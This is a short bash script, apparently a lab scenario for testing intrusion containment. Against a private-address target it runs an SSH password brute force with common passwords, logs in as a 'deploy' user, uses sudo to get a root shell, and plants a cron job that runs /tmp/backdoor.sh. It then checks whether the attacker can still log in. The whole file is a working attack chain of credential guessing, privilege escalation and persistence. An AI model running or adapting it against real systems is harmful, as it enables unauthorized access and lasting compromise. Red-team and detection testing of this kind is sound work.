#!/bin/bash
# Scenario S3, live: SSH brute force -> sudo root shell -> cron persistence. Lab target only.
TARGET=10.10.0.20
SSH="timeout 25 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=5"

echo "[1] brute force"
for p in 123456 password admin qwerty letmein welcome monkey dragon football iloveyou abc123 sunshine; do
  sshpass -p "$p" $SSH deploy@$TARGET true 2>/dev/null
done
sleep 5

echo "[2] login, sudo root shell, [3] cron persistence 10 s later (same session)"
sshpass -p deploy123 $SSH deploy@$TARGET \
  "echo deploy123 | sudo -S -p '' /bin/bash -c 'sleep 10; echo \"* * * * * /tmp/backdoor.sh\" | crontab -'"

echo "[4] try to get back in"
if sshpass -p deploy123 $SSH deploy@$TARGET true 2>/dev/null; then
  echo "    attacker still has access"
else
  echo "    access denied: contained"
fi
